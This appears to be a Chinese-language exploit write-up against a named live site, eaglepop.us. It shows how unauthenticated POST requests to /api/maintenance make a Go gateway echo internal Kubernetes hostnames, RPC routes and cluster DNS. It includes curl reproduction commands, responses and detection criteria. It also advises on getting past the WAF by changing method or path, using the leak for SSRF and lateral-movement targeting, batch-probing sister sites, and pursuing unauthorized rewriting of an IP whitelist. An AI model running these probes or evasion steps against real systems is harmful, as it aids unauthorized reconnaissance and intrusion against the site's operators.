# EaglePOP Go 网关 /api/maintenance 未授权错误回显（K8s 内部拓扑泄露）

## 结论

`/api/maintenance/**` 由 Go 网关处理，未鉴权且未脱敏错误信息。请求被反向转发到 K8s
内部服务，转发失败时把 Go `net/http` 的原始错误原样写回响应体，泄露：

- 内部 Service 名与端口：`international-game-service.global.svc.cluster.local:8080`
- 内部 RPC 路由与方法：`/rpc/gameConfig/configIpWhite/getConfiIpWhitesByTid?tid=`
- 集群 DNS 服务器：`172.20.0.10:53`

严重度 low（纯情报面，无直接数据/权限获取），但可作为内网服务枚举与 SSRF 目标定位的坐标。

## 前置条件

- 目标 443 可达，且 `/api/maintenance/**` 前缀被网关放行到公网（无需任何凭据）。
- 无需 token / Cookie / 签名。
- 执行机若有系统代理，先确认直连，避免代理错误页污染判据。

## 复现请求

```http
POST /api/maintenance/notice/announcement/getInfo HTTP/2
Host: eaglepop.us
Content-Type: application/json

{}
```

```bash
curl -sS -D - -X POST -H 'Content-Type: application/json' -d '{}' \
  https://eaglepop.us/api/maintenance/notice/announcement/getInfo
```

## 实测响应

```
HTTP/2 400
content-type: text/plain; charset=utf-8

Post "http://international-game-service.global.svc.cluster.local:8080/rpc/gameConfig/configIpWhite/getConfiIpWhitesByTid?tid=": dial tcp: lookup international-game-service.global.svc.cluster.local on 172.20.0.10:53: no such host
```

注意：这里报的是 `no such host`（该集群内 DNS 解析不到该名字），但**这不影响结论**——
本次要判的是「内部主机名/端口/路由/集群 DNS 是否泄露到公网」，而不是能否连通。

## 对照（证明是网关回显，不是通用错误页）

```bash
curl -sS -D - -X POST -H 'Content-Type: application/json' -d '{}' \
  https://eaglepop.us/api/log-files
# → HTTP 200
# {"code":500,"message":"Service abnormality..."}
```

同一主机的 `/api/log-files` 由另一个后端处理，返回统一业务信封、不回显内部细节；
`/api/maintenance` 则把内部 dial 错误原样吐出 ⇒ 两条不同的后端分支，后者是 Go 网关直通。

## 判据

命中 = 同时满足：

1. HTTP 状态为 4xx/5xx，`content-type: text/plain`（Go `http.Error` 特征）；
2. body 含 `dial tcp` / `lookup` / `Post "http://` 等 Go net/http 原始错误片段；
3. 片段中出现 `*.svc.cluster.local`、内网 `IP:port` 或 `on <ip>:53` 形式的 DNS 服务器。

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 拿到 502/统一错误页 | 走了系统代理或 CDN 缓存 | `--noproxy '*'`、加 `Cache-Control: no-cache` |
| 403/直接拦截 | 前置 WAF 拦了该前缀 | 换方法（GET/PUT）或换同网关其他 maintenance 子路径 |
| `{"code":500,"message":"Service abnormality..."}` | 该路径不在出问题的分支 | 换前缀：`/api/maintenance/`、`/api/dev/`、`/api/internal/` |
| 回显真实内网 IP 而非 no such host | 集群内能解析但连不通 | 价值更高，直接作为 SSRF/横向目标坐标 |

## 情报用途

- 得到 `<svc>.<ns>.svc.cluster.local:<port>` → 命名空间/服务枚举。
- 得到集群 DNS `172.20.0.10:53` → 判断为 K8s 集群 + Go 网关的同套白标部署。
- 同套代码换域名即部署（EaglePOP 站群特性），可在姊妹站点复用同一路径做批量探测。
- 内部 `/rpc/gameConfig/configIpWhite/*` 命名暗示存在 IP 白名单配置接口，是后续
  「未授权改写白名单 / 拿内部配置」方向的线索入口（本条目未验证）。
